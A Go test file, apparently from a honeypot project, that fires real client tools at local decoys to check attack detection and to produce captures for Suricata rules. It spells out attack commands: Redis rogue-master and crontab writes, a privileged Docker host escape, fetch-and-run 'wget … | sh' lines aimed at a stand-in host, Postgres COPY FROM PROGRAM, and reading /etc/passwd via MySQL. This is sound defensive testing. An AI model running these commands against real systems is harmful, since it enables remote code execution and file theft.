package listener

import (
	"fmt"
	"net"
	"os"
	"os/exec"
	"testing"
	"time"
)

// Real attack tools against the decoys, each attack on its own connection:
// redis-cli, the docker CLI, curl, psql, the MySQL client and adb. Each decoy
// must name the attack; the traffic, captured on the loopback interface, is
// what tests/fixtures/suricata/*.pcap hold for the Suricata rules
// (tests/test_suricata_traffic.py). Run with DF_ATTACK_TOOLS=1; a tool that is
// not installed is skipped. "ATTACK <name> <port>" lines say which port each
// attack used, to split a capture.
func TestAttackToolsForSuricata(t *testing.T) {
	if os.Getenv("DF_ATTACK_TOOLS") == "" {
		t.Skip("set DF_ATTACK_TOOLS=1")
	}
	attacks := []struct {
		exploit, protocol, tool string
		args                    func(host, port string) []string
		env                     []string
	}{
		{"redis-rogue-master", "redis", "redis-cli", func(h, p string) []string {
			return []string{"-h", h, "-p", p, "SLAVEOF", "203.0.113.7", "21000"}
		}, nil},
		{"redis-module-load", "redis", "redis-cli", func(h, p string) []string {
			return []string{"-h", h, "-p", p, "MODULE", "LOAD", "/tmp/exp.so"}
		}, nil},
		{"redis-file-write", "redis", "redis-cli", func(h, p string) []string {
			return []string{"-h", h, "-p", p, "CONFIG", "SET", "dir", "/var/spool/cron/crontabs"}
		}, nil},
		{"docker-host-escape", "docker-api", "docker", func(h, p string) []string {
			return []string{"-H", "tcp://" + h + ":" + p, "create", "--privileged", "-v", "/:/host", "alpine:3.22", "chroot", "/host"}
		}, []string{"DOCKER_CONFIG=" + os.TempDir()}},
		{"docker-container-create", "docker-api", "curl", func(h, p string) []string {
			return []string{"-s", "-m", "5", "-H", "Content-Type: application/json", "-d",
				`{"Image":"alpine:3.22","Cmd":["sh","-c","wget -qO- http://203.0.113.7/x.sh | sh"]}`,
				"http://" + h + ":" + p + "/v1.43/containers/create"}
		}, nil},
		{"elasticsearch-script-exec", "elasticsearch", "curl", func(h, p string) []string {
			return []string{"-s", "-m", "5", "-H", "Content-Type: application/json", "-d",
				`{"size":1,"script_fields":{"x":{"script":"java.lang.Math.class.forName(\"java.lang.Runtime\").getRuntime().exec(\"id\")"}}}`,
				"http://" + h + ":" + p + "/_search"}
		}, nil},
		{"postgres-command-exec", "postgres", "psql", func(h, p string) []string {
			return []string{"-h", h, "-p", p, "-U", "postgres", "-d", "postgres", "-w", "-c",
				"CREATE TABLE cmd(o text); COPY cmd FROM PROGRAM 'id';"}
		}, []string{"PGPASSWORD=postgres", "PGSSLMODE=disable", "PGCONNECT_TIMEOUT=3"}},
		{"mysql-file-access", "mysql", "mysql", func(h, p string) []string {
			return []string{"-h", h, "-P", p, "-u", "root", "-proot", "--ssl-mode=DISABLED", "--connect-timeout=3", "-e",
				"SELECT LOAD_FILE('/etc/passwd');"}
		}, nil},
		{"adb-shell-exec", "adb", "sh", func(h, p string) []string {
			return []string{"-c", fmt.Sprintf("adb connect %s:%s >/dev/null; adb -s %s:%s shell 'cd /data/local/tmp; "+
				"wget http://203.0.113.7/b.sh; sh b.sh'; adb disconnect %s:%s", h, p, h, p, h, p)}
		}, []string{"ADB_VENDOR_KEYS=/nonexistent"}},
	}
	for _, a := range attacks {
		t.Run(a.exploit, func(t *testing.T) {
			if _, err := exec.LookPath(a.tool); err != nil {
				t.Skip(a.tool + " not installed")
			}
			if a.protocol == "adb" {
				if _, err := exec.LookPath("adb"); err != nil {
					t.Skip("adb not installed")
				}
			}
			addr, rec := protoEngine(t, a.protocol, "research")
			host, port, _ := net.SplitHostPort(addr)
			cmd := exec.Command(a.tool, a.args(host, port)...)
			cmd.Env = append(os.Environ(), a.env...)
			done := make(chan []byte, 1)
			go func() { out, _ := cmd.CombinedOutput(); done <- out }()
			var out []byte
			select {
			case out = <-done:
			case <-time.After(20 * time.Second):
				cmd.Process.Kill()
				out = <-done
			}
			fmt.Printf("ATTACK %s %s\n", a.exploit, port)
			deadline := time.Now().Add(5 * time.Second)
			for time.Now().Before(deadline) {
				rec.mu.Lock()
				for _, ev := range rec.events {
					if ev.Detail != nil && ev.Detail.Session != nil && ev.Detail.Session.Exploit == a.exploit {
						rec.mu.Unlock()
						return
					}
				}
				rec.mu.Unlock()
				time.Sleep(50 * time.Millisecond)
			}
			rec.mu.Lock()
			defer rec.mu.Unlock()
			seen := []string{}
			for _, ev := range rec.events {
				if ev.Detail != nil && ev.Detail.Session != nil {
					seen = append(seen, ev.Detail.Session.Exploit)
				}
			}
			t.Errorf("%s: no %s event (sessions %q); tool said: %s", a.tool, a.exploit, seen, out)
		})
	}
}
